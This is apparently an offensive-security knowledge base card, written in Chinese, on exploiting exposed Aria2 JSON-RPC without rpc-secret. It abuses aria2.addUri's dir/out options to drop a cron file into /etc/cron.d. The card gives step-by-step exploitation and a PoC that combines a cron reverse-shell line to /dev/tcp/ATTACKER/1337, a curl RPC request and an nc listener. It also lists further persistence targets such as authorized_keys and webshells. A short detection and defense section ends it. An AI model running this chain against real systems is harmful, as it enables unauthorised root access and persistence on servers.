---
id: web-generic-aria2-jsonrpc-adduri-dir-arbitrary-file-write-cron-rce
title: Aria2 JSON-RPC 未授权任意文件写入：addUri 的 dir/out 选项指定落盘路径，写 /etc/cron.d 计划任务反弹 Shell
type: scenario
domain: web
path: web/generic
technique: aria2-jsonrpc-adduri-dir-out-arbitrary-file-write-cron
tags:
- aria2
- json-rpc
- arbitrary-file-write
- cron
- rce
- linux
- persistence
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1164
  verified_at: '2026-12-13T14:34:10+08:00'
  notes: 已对照原文及全部9张截图核对：YAAW设置RPC地址、添加任务URL为攻击者shell、文件名shell、目录/etc/cron.d，写入cron格式payload后nc收到root反弹shell（whoami=root）与截图一致；dir/out等价aria2.addUri选项为背景知识且准确；原文未写受影响版本，未设versions；与既有写cron类卡片入口不同，非重复
url: /docs/web/generic/web-generic-aria2-jsonrpc-adduri-dir-arbitrary-file-write-cron-rce/
draft: false
kb_aliases:
- Aria2 任意文件写入
- aria2.addUri dir 任意目录
- Aria2 RPC 写 cron
- YAAW 写计划任务
- aria2 未授权 RPC 持久化
---

## 一句话结论

当 Aria2 的 JSON-RPC 对外暴露且未设置 `rpc-secret` 时，`aria2.addUri` 的下载选项 `dir`（输出目录）与 `out`（文件名）没有任何路径限制，把 `dir` 指向 `/etc/cron.d`、`out` 设为无点号文件名，即可让 Aria2 下载攻击者服务器上的 cron 格式文件并落盘到该目录，cron 随后按文件内容中的用户字段（如 root）周期性执行其中的反弹 shell 命令，形成写入到命令执行。

## 原理

- **Aria2 与 JSON-RPC**：Aria2 通过 HTTP 的 `/jsonrpc`（默认 6800 端口）提供 JSON-RPC；Web 前端（YAAW、AriaNg 等）只是把界面操作转换成 `aria2.addUri` 等 RPC 调用。配置 `enable-rpc=true`、`rpc-listen-all=true`、`rpc-secure=false` 且未设置 `rpc-secret` 时，任何能访问该端口的人都可以调用。
- **dir/out 是每次下载的选项**：`aria2.addUri` 的第二个参数是 options，其中 `dir` 决定本次下载的输出目录、`out` 决定保存的文件名。Aria2 只按运行用户的文件权限写入，不对目标路径做白名单或“必须位于下载目录内”的校验，因此可达任意可写路径。
- **下载内容完全可控**：文件内容来自攻击者 HTTP 服务器，格式不受 Aria2 约束；把内容写成 cron 文件即可。
- **/etc/cron.d 的执行语义**：cron 会扫描 `/etc/cron.d` 下的文件（文件名不含点号、属主为 root 且组/其他不可写时生效），每个文件是带用户字段的系统 crontab 格式，如 `*/1 * * * * root <command>` 表示每分钟以 root 执行。攻击者文件被下载为 root 属主时（Aria2 以 root 运行）即满足条件。
- **为什么是完整链**：写入路径（任意目录）与内容（攻击者服务器）均由攻击者控制，cron 是现成的触发方，不需要应用本身再执行任何逻辑；原文在 Aria2 环境中写 `/etc/cron.d/shell`，一分钟内获得 root 反弹 shell。
- **其他落点**：同一原语也可写 `~/.ssh/authorized_keys`、服务的配置/钩子文件、Web 根目录下的脚本等，取决于 Aria2 进程权限与目标系统上的触发机制。

## 触发条件

- 目标 Aria2 JSON-RPC 可达：`enable-rpc=true`、`rpc-listen-all=true`（或端口对外暴露），且无 `rpc-secret` 或密钥可知。
- Aria2 进程对目标目录有写权限：写 `/etc/cron.d` 需要该进程以 root 运行（容器内 root 或宿主 root）；非 root 时改选其可写的其他触发点。
- 目标系统/容器内 cron 处于运行状态并扫描所写目录（容器场景需注意 /etc/cron.d 是否与宿主或 cron 进程共享）。
- 攻击者可自建 HTTP 服务托管恶意 cron 文件，目标可出网访问。

## 利用步骤

1. 确认 RPC 可用：访问 `http://target:6800/jsonrpc`，或在前端（如 YAAW）设置该 RPC 地址。
2. 在攻击者 HTTP 服务器放置 cron 格式文件（文件名不含点号），内容例如：
   `*/1 * * * * root /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/1337 0>&1'`
3. 通过前端“添加任务”或直接发 RPC，把下载 URL 指向该文件，目录填 `/etc/cron.d`，文件名填 `shell`（等价于 `aria2.addUri` 的 options `{"dir":"/etc/cron.d","out":"shell"}`）。
4. Aria2 下载并落盘 `/etc/cron.d/shell`；等待 cron 调度（原文为每分钟）。
5. 在攻击端监听端口，收到以 cron 用户（root）身份执行的反弹 shell。

## PoC

```bash
# 1) 恶意 cron 文件（托管在攻击者 HTTP 服务器上）
# */1 * * * * root /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/1337 0>&1'

# 2) 直接调用 RPC（YAAW「添加任务」界面等价：URL / 文件名 out / 目录 dir）
curl -s http://TARGET:6800/jsonrpc -H 'Content-Type: application/json' -d '{
  "jsonrpc":"2.0","id":"1","method":"aria2.addUri",
  "params":[["http://ATTACKER/shell.cron"],{"dir":"/etc/cron.d","out":"shell"}]
}'

# 3) 攻击端监听
nc -lvnp 1337
```

## 变体与关联

- **文件写入落点替换**：`~/.ssh/authorized_keys`（写公钥后直接 SSH 登录）、systemd unit、`/etc/profile.d/*.sh`、Web 目录下的 webshell 文件等；限制条件是 Aria2 进程对该路径可写且存在对应触发机制。
- **同类“下载器按用户选项落盘”原语**：wget/curl 等命令拼接下载目录/文件名时的路径注入、其他带 `dir`/`out` 选项的下载服务；本卡只覆盖 Aria2 RPC。
- **前端只是壳**：YAAW/AriaNg 的“目录”“文件名”字段最终就是 RPC 的 `dir`/`out`，直接发 HTTP 请求即可复现。
- **关联卡片**：其他“管理端文件写入到 RCE”思路见 `[[web-golang-1panel-files-save-arbitrary-file-write-authorized-keys]]`；与 Cloudreve 存储策略改 Aria2 钩子的组合链见 `[[web-golang-cloudreve-storage-policy-local-path-aria2-hook-rce]]`。

## 检测与防御

- 防御：为 RPC 设置强 `rpc-secret` 并禁用匿名访问；`rpc-listen-all=false` 只监听可信地址，配合防火墙/安全组限制 6800；Aria2 以最小权限用户运行，避免其可写 `/etc/cron.d`、`/root` 等敏感目录；`rpc-secure=true` 或置于受控反代之后。
- 检测：Aria2 日志中出现下载目标目录不在预期下载目录、文件名与下载 URL 不匹配的任务；`/etc/cron.d`、`authorized_keys`、`/etc/profile.d` 等路径出现新文件的审计告警；cron 触发后的异常外连与 shell 进程。
